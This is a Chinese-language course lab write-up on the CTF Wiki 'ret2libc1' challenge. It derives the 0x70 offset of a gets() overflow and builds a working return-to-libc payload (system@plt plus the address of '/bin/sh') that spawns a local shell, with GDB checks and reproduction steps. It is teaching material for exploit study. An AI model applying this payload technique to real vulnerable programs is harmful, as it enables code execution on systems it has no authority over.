# ret2libc1 阶段 4 分析

本文记录课程实验 2A 阶段 4 中 ret2libc1 的本地分析与复现。题目来自
CTF Wiki 基础 ROP 页面使用的 `ret2libc1`，与课件第 39-48 页一致。

**结论**：程序有 `gets` 栈溢出，二进制中同时存在 `system@plt` 和
`"/bin/sh"`。按 i386 cdecl 约定构造 `system` 的栈帧：

```text
'A' * 0x70 + p32(system@plt) + p32(占位返回地址) + p32("/bin/sh")
```

即可执行 `system("/bin/sh")`。实际验证：连续 5 次得到
`STAGE4_LIBC1_OK_42`。

## 1. 题目获取与校验

| 项目 | 内容 |
| --- | --- |
| 题目 | CTF Wiki 基础 ROP 示例 `ret2libc1` |
| 来源仓库 | <https://github.com/ctf-wiki/ctf-challenges> |
| 来源提交 | `18d67d158d0729fca20597723c763f475f7968cd`（master，2025-05-01） |
| 源文件路径 | `pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc1/ret2libc1` |
| GitHub blob SHA-1 | `981c15da95682709345bd9178b348a65a9f997c1` |
| 下载日期（UTC） | 2026-11-29 |
| 文件大小 | 9989 字节 |
| SHA-256 | `c5603c89e49279a685d515b16721a7a219e8c4b99884aa6ae1a7899619389344` |

本地文件位于 `cases/ret2libc1/target/ret2libc1`。上游未声明再分发许可，
二进制不提交到本仓库，`target/` 已在 `.gitignore` 中忽略。

获取与校验：

```bash
mkdir -p cases/ret2libc1/target
curl -L -o cases/ret2libc1/target/ret2libc1 \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc1/ret2libc1
chmod +x cases/ret2libc1/target/ret2libc1
sha256sum cases/ret2libc1/target/ret2libc1
# c5603c89e49279a685d515b16721a7a219e8c4b99884aa6ae1a7899619389344
```

`git hash-object` 结果为 `981c15da95682709345bd9178b348a65a9f997c1`，
与上游 blob 一致。

## 2. 文件与架构

```text
ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked,
interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.24,
BuildID[sha1]=fb89c86b266de4ff294489da59959a62f7aa1e61,
with debug_info, not stripped
```

- 32 位 i386，动态链接；运行时使用系统 32 位 libc（本环境 glibc 2.35）。
- 本题使用的 `system@plt` 和 `"/bin/sh"` 都在主程序内，地址由 No PIE
  保证固定；不需要知道 libc 的加载基址。
- 运行时环境：WSL2 / Ubuntu 22.04.5，内核
  `6.6.87.2-microsoft-standard-WSL2`，GDB 12.1。

## 3. 保护机制

`checksec`（pwntools 4.15.1）实际输出：

```text
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
Debuginfo:  Yes
```

程序头：

```text
LOAD      0x000000 0x08048000 0x08048000 0x00844 0x00844 R E 0x1000
LOAD      0x000f08 0x08049f08 0x08049f08 0x00138 0x001dc RW  0x1000
GNU_STACK 0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
GNU_RELRO 0x000f08 0x08049f08 0x08049f08 0x000f8 0x000f8 R   0x1
```

| 保护 | 实际状态 | 对本题的影响 |
| --- | --- | --- |
| RELRO | Partial | 与本题无关；不修改 GOT。 |
| Stack Canary | 未启用 | 覆盖返回地址没有保护值检查。 |
| NX | 已启用 | 不执行栈上数据；本题复用已有 `system@plt` 代码。 |
| PIE | 未启用 | `main`、PLT 和 `.rodata` 地址固定。 |
| ASLR | 系统开启 | 不影响固定 PLT/`.rodata` 地址；本题不依赖栈或 libc 运行时地址。 |

## 4. 输入路径与偏移

关键源码（上游 `ret2libc1.c`）：

```c
char *shell = "/bin/sh";
char buf2[100];

void secure(void)
{
    ...
    if(input == secretcode)
        system("shell!?");
}

int main(void)
{
    ...
    char buf1[100];

    printf("RET2LIBC >_<\n");
    gets(buf1);

    return 0;
}
```

`main`（`0x08048618`）的关键反汇编：

```asm
08048618 <main>:
 ...
 8048677: 8d 44 24 1c           lea    eax,[esp+0x1c]
 804867b: 89 04 24              mov    DWORD PTR [esp],eax
 804867e: e8 ad fd ff ff        call   8048430 <gets@plt>
 8048683: b8 00 00 00 00        mov    eax,0x0
 8048688: c9                    leave
 8048689: c3                    ret
```

序言与前面几题相同：`and esp,-16`、`add esp,-0x80` 后
`esp = ebp-0x88`，`s = esp+0x1c = ebp-0x6c`。因此：

- `s` 到保存的 `ebp`：`0x6c`；
- 返回地址在 `ebp+4`，覆盖距离 `0x6c + 4 = 0x70`。

GDB 在 `call gets`（`0x0804867e`）处实测：

```text
s(eax) = 0xffffd28c
ebp    = 0xffffd2f8
ebp-s  = 0x6c (108)
return address at 0xffffd2fc
```

## 5. 目标要素与 cdecl 调用约定

| 要素 | 地址 | 说明 |
| --- | --- | --- |
| `system@plt` | `0x08048460` | 主程序 PLT 中的 `system` 导入桩 |
| `"/bin/sh"` | `0x08048720` | `.rodata` 中的字符串 |

`secure()` 内部调用了 `system("shell!?")`，所以可执行文件中存在
`system` 的 PLT 项；`shell = "/bin/sh"` 使字符串也保留在 `.rodata`。
我们不需要进入 `secure()`，而是直接调用 `system@plt`。

i386 使用 **cdecl** 调用约定：函数参数从右向左压栈，返回地址在
`[esp]`，第一个参数在 `[esp+4]`。通过 `ret` 进入 `system@plt` 时，
栈布局必须满足：

```text
[esp]   = system 的返回地址（占位）
[esp+4] = 第一个参数（"/bin/sh" 的地址）
```

因此 payload 在覆盖返回地址后依次放置 `system@plt`、占位返回地址、
`"/bin/sh"`。`system()` 内部会 `fork` 子进程并执行字符串表示的命令；
这里的返回地址 `0xcccccccc` 只是占位，shell 退出后进程可能崩溃，不影响
进入 shell 的判定。

**与 ret2syscall 的区别**：这里调用的是 C 库函数 `system`（通过 PLT
进入 libc），不是直接发起系统调用；但同样不需要执行栈上数据。

**与 ret2libc3 的区别**：本题的 `system@plt` 和字符串都在程序内，地址
固定，不需要泄漏 libc 基址；ret2libc3 才会重点处理 PLT/GOT 与 libc 基址。

## 6. 栈布局与 payload

```text
高地址
+----------------------------+
| system 的第一个参数          |  ebp+12，偏移 0x78 -> "/bin/sh"
+----------------------------+
| system 的返回地址（占位）    |  ebp+8， 偏移 0x74 -> 0xcccccccc
+----------------------------+
| main 的返回地址             |  ebp+4， 偏移 0x70 -> system@plt
+----------------------------+
低地址
```

payload（124 字节）：

```python
b"A" * 0x70
+ p32(0x08048460)   # system@plt
+ p32(0xcccccccc)   # 占位返回地址
+ p32(0x08048720)   # "/bin/sh"
```

## 7. GDB 验证

在 `main` 的 `ret`（`0x08048689`）和 `system@plt`（`0x08048460`）处断下：

```text
before ret: eip=0x8048689 esp=0xffffd2fc
first stack word = 0x8048460
Breakpoint 2, 0x08048460 in system@plt ()
at system@plt: [esp]=0xcccccccc [esp+4]=0x8048720
0x8048720: "/bin/sh"
```

证明返回地址被改写为 `system@plt`，且 `system` 入口处
`[esp+4]` 正是 `"/bin/sh"`。对应脚本：`debug/check_flow.gdb`。

## 8. 实际结果

```text
[*] payload 长度：124 字节
[*] system@plt=0x8048460, /bin/sh=0x8048720, offset=0x70
[+] 验证通过：system('/bin/sh') 执行了 echo STAGE4_LIBC1_OK_42
```

连续运行 5 次，5/5 通过。

## 9. 失败与修正记录

本阶段未出现 exploit 运行失败。验证中确认/处理了两点：

1. `system` 返回后的 `0xcccccccc` 是占位地址。shell 退出后进程可能
   崩溃，这是预期现象，不是利用失败；成功判定以 shell 内执行
   `echo STAGE4_LIBC1_OK_42` 为准。
2. `gets` 使用 stdio 缓冲，若验证命令与 payload 同时到达，可能被
   `gets` 预读。脚本在发送 payload 后等待 `--delay`（默认 0.3 秒）
   再发送命令；GDB 验证用单行输入文件，不涉及第二次读取。

## 10. 限制与结论失效条件

- 地址依赖该二进制且 No PIE；重新编译或开启 PIE 后 PLT 地址可能改变。
- 本题依赖二进制中存在 `system@plt` 和 `"/bin/sh"`；若删除任一要素，
  需要改用 ret2libc2/ret2libc3 的思路。
- 动态链接的 libc 版本会影响 `system` 的实际实现，但本脚本只使用
  主程序 PLT 的固定地址，不需要 libc 基址。
- 若启用 canary，覆盖返回地址前会触发检查。
- 获得的是题目进程的本地 shell，权限与启动题目进程的用户相同。

## 11. 干净环境的复现步骤

```bash
git clone https://github.com/zhangxiaopenpen/rop-2a-2026.git
cd rop-2a-2026
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

mkdir -p cases/ret2libc1/target
curl -L -o cases/ret2libc1/target/ret2libc1 \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc1/ret2libc1
chmod +x cases/ret2libc1/target/ret2libc1
sha256sum cases/ret2libc1/target/ret2libc1
# 必须为 c5603c89e49279a685d515b16721a7a219e8c4b99884aa6ae1a7899619389344

python cases/ret2libc1/solve.py --check
```

## 12. 验收对照

| 阶段 4（ret2libc1）验收项 | 对应内容 |
| --- | --- |
| 已有函数与字符串的分析 | 第 5 节 |
| 调用约定与栈帧构造 | 第 5、6 节 |
| 偏移推导与实际验证 | 第 4、7 节 |
| 脚本只针对本地授权题目 | 第 6、8 节 |
| 成功、失败、限制 | 第 8-10 节 |

## 13. 提交记录

- 阶段 4（ret2libc1）主体提交：`a0f993b`（与 ret2libc2 同一提交）。
- 后续文档修正提交：见 `git log --oneline -- cases/ret2libc1`。
- 远端分支：`origin/main`。

## 参考资料

- 课程课件《实验 2 讲解 2026.pdf》，第 39-48 页。
- CTF Wiki 基础 ROP：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>
- 题目仓库：<https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc1>
- 题目源码与参考脚本来自上述仓库（`ret2libc1.c`、`exploit.py`）；本文的
  偏移推导、GDB 验证与脚本为本次实验实际完成。
